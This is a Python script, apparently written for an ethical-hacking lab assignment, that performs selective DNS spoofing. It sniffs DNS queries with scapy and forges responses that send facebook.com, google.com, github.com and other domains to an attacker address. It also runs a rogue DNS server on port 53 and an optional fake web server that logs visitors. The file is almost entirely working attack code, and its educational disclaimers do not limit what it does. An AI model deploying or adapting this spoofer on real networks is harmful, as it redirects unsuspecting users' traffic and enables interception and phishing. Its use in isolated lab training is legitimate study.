#!/usr/bin/env python3
"""
dns_spoof.py — Selective DNS Spoofing Tool for Ethical Hacking Lab
FOR EDUCATIONAL USE ONLY - Use only in isolated lab environments

Task 3: Hybrid DNS spoofer with packet interception + server mode
"""

import argparse
import json
import threading
import socketserver
import os
import sys
from datetime import datetime
from scapy.all import sniff, send, IP, UDP, DNS, DNSQR, DNSRR

# Default configuration - can be overridden by config file
DEFAULT_CONFIG = {
    "target_domains": {
        "facebook.com": "192.168.1.100",
        "google.com": "192.168.1.100", 
        "youtube.com": "192.168.1.100",
        "twitter.com": "192.168.1.100",
        "github.com": "192.168.1.100",
        "example.com": "192.168.1.100"
    },
    "attacker_ip": "192.168.1.100"
}

def setup_evidence_directories():
    """Create required directories for lab evidence"""
    directories = ['pcap_files', 'evidence']
    for directory in directories:
        os.makedirs(directory, exist_ok=True)
    
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    return timestamp

def create_config_file(config_path="dns_config.json"):
    """Create default config file if it doesn't exist"""
    if not os.path.exists(config_path):
        with open(config_path, 'w') as f:
            json.dump(DEFAULT_CONFIG, f, indent=2)
        print(f"[INFO] Created default config file: {config_path}")
        return True
    return False

def start_fake_server(port=80):
    """Start simple fake web server to demonstrate redirection"""
    import http.server
    import socketserver
    from datetime import datetime
    
    class FakeRequestHandler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format, *args):
            # Save requests to evidence
            with open("evidence/fake_server_access.log", "a") as f:
                f.write(f"[{datetime.now()}] {self.client_address[0]} - {format % args}\n")
        
        def do_GET(self):
            self.send_response(200)
            self.send_header('Content-Type', 'text/html')
            self.end_headers()
            
            html = f"""
<!DOCTYPE html>
<html>
<head><title>DNS Spoofing Successful</title></head>
<body>
    <h1>🎯 DNS Spoofing Successful!</h1>
    <p>You requested: {self.path}</p>
    <p>Your IP: {self.client_address[0]}</p>
    <p>Time: {datetime.now()}</p>
    <hr>
    <p><strong>This demonstrates successful DNS redirection for Task 3!</strong></p>
    <p>FOR EDUCATIONAL USE ONLY</p>
</body>
</html>
            """
            self.wfile.write(html.encode())
        
        def do_POST(self):
            self.do_GET()
    
    try:
        with socketserver.TCPServer(("0.0.0.0", port), FakeRequestHandler) as httpd:
            print(f"[INFO] Fake web server running on port {port}")
            httpd.serve_forever()
    except Exception as e:
        print(f"[ERROR] Fake server failed: {e}")

class DNSHandler(socketserver.BaseRequestHandler):
    def __init__(self, config, log_file, *args, **kwargs):
        self.config = config
        self.log_file = log_file
        super().__init__(*args, **kwargs)
    
    def handle(self):
        """Handle direct DNS queries on port 53"""
        data, sock = self.request
        
        try:
            query = DNS(data)
            if query.qr == 0 and query.qdcount > 0:  # Query
                domain = query.qd.qname.decode().rstrip('.')
                client_ip = self.client_address[0]
                
                print(f"[DNS SERVER] Query for {domain} from {client_ip}")
                
                # Log the query
                with open(self.log_file, 'a') as f:
                    f.write(f"[{datetime.now()}] SERVER Query: {domain} from {client_ip}\n")
                
                if domain in self.config.get('target_domains', {}):
                    fake_ip = self.config['target_domains'][domain]
                    
                    response = DNS(
                        id=query.id,
                        qr=1, aa=1, rd=1, ra=1,
                        qdcount=1, ancount=1,
                        qd=query.qd,
                        an=DNSRR(
                            rrname=query.qd.qname,
                            type=1, rclass=1, ttl=300,
                            rdata=fake_ip
                        )
                    )
                    
                    sock.sendto(bytes(response), self.client_address)
                    print(f"[DNS SERVER] Spoofed {domain} -> {fake_ip}")
                    
                    # Log the spoofed response
                    with open(self.log_file, 'a') as f:
                        f.write(f"[{datetime.now()}] SERVER Spoofed: {domain} -> {fake_ip} for {client_ip}\n")
                        
        except Exception as e:
            print(f"[DNS SERVER] Error: {e}")

class HybridDNSSpoofer:
    def __init__(self, config_file, interface):
        # Load or create config
        if not os.path.exists(config_file):
            print(f"[INFO] Config file not found. Creating default: {config_file}")
            with open(config_file, 'w') as f:
                json.dump(DEFAULT_CONFIG, f, indent=2)
        
        with open(config_file, 'r') as f:
            self.config = json.load(f)
        
        self.interface = interface
        self.target_domains = self.config.get('target_domains', {})
        
        # Setup logging
        timestamp = setup_evidence_directories()
        self.log_file = f"evidence/dns_spoof_log_{timestamp}.txt"
        
        # Initialize log
        with open(self.log_file, 'w') as f:
            f.write(f"# DNS Spoofing Log - Task 3\n")
            f.write(f"# Started: {datetime.now()}\n")
            f.write(f"# Interface: {interface}\n")
            f.write(f"# Target domains: {list(self.target_domains.keys())}\n\n")
        
        print(f"[INFO] DNS Spoofer starting on {interface}")
        print(f"[INFO] Target domains: {list(self.target_domains.keys())}")
        print(f"[INFO] Logging to: {self.log_file}")
        
    def packet_handler(self, packet):
        """Handle intercepted DNS packets"""
        if packet.haslayer(DNS) and packet.haslayer(UDP):
            dns_layer = packet[DNS]
            
            if dns_layer.qr == 0 and dns_layer.qdcount > 0:  # Query
                domain = dns_layer.qd.qname.decode().rstrip('.')
                src_ip = packet[IP].src
                
                print(f"[PACKET] DNS query for {domain} from {src_ip}")
                
                # Log the intercepted query
                with open(self.log_file, 'a') as f:
                    f.write(f"[{datetime.now()}] PACKET Query: {domain} from {src_ip}\n")
                
                if domain in self.target_domains:
                    fake_ip = self.target_domains[domain]
                    
                    response = IP(src=packet[IP].dst, dst=packet[IP].src) / \
                              UDP(sport=packet[UDP].dport, dport=packet[UDP].sport) / \
                              DNS(id=dns_layer.id, qr=1, aa=1, rd=1, ra=1,
                                  qdcount=1, ancount=1,
                                  qd=dns_layer.qd,
                                  an=DNSRR(rrname=dns_layer.qd.qname, type=1, 
                                           rclass=1, ttl=300, rdata=fake_ip))
                    
                    send(response, verbose=False, iface=self.interface)
                    print(f"[PACKET] Spoofed {domain} -> {fake_ip}")
                    
                    # Log the spoofed response
                    with open(self.log_file, 'a') as f:
                        f.write(f"[{datetime.now()}] PACKET Spoofed: {domain} -> {fake_ip} for {src_ip}\n")
    
    def start_dns_server(self):
        """Start DNS server on port 53"""
        try:
            handler = lambda *args, **kwargs: DNSHandler(self.config, self.log_file, *args, **kwargs)
            server = socketserver.UDPServer(("0.0.0.0", 53), handler)
            print(f"[INFO] DNS server listening on port 53")
            server.serve_forever()
        except Exception as e:
            print(f"[ERROR] DNS server failed: {e}")
    
    def start_packet_capture(self):
        """Start packet interception"""
        try:
            print(f"[INFO] Starting packet capture on {self.interface}")
            sniff(iface=self.interface, filter="udp port 53", prn=self.packet_handler)
        except Exception as e:
            print(f"[ERROR] Packet capture failed: {e}")
    
    def start(self):
        """Start both DNS server and packet capture"""
        # Start DNS server in separate thread
        server_thread = threading.Thread(target=self.start_dns_server)
        server_thread.daemon = True
        server_thread.start()
        
        # Start packet capture in main thread
        self.start_packet_capture()

def main():
    parser = argparse.ArgumentParser(description="Hybrid DNS Spoofer - Task 3")
    parser.add_argument("-c", "--config", default="dns_config.json", help="Config file (JSON)")
    parser.add_argument("-i", "--interface", required=True, help="Network interface")
    parser.add_argument("--fake-server", action="store_true", help="Start fake web server")
    parser.add_argument("--fake-port", type=int, default=80, help="Fake server port")
    
    args = parser.parse_args()
    
    print("=== DNS Spoofer - Task 3 ===")
    print("FOR EDUCATIONAL USE ONLY")
    
    if os.geteuid() != 0:
        print("[ERROR] Run with sudo")
        sys.exit(1)
    
    # Start fake web server if requested
    if args.fake_server:
        print(f"[INFO] Starting fake web server on port {args.fake_port}")
        server_thread = threading.Thread(target=start_fake_server, args=(args.fake_port,))
        server_thread.daemon = True
        server_thread.start()
    
    # Create config if it doesn't exist
    create_config_file(args.config)
    
    # Start DNS spoofer
    spoofer = HybridDNSSpoofer(args.config, args.interface)
    
    try:
        spoofer.start()
    except KeyboardInterrupt:
        print("\n[INFO] DNS spoofer stopped")
        print(f"[INFO] Check logs: {spoofer.log_file}")
        print("[INFO] Check evidence/ directory for all deliverables")

if __name__ == "__main__":
    main()